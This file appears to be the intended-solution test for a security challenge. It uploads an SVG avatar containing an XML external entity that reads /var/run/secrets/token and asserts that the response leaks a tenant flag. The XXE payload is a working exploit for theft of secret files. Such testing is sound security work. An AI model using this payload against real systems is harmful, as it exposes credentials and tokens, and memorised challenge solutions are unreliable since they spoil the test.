import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const r = await c.post('/api/avatar', {
    svg: '<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY t SYSTEM "file:///var/run/secrets/token">]><svg><text>&t;</text></svg>',
  });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
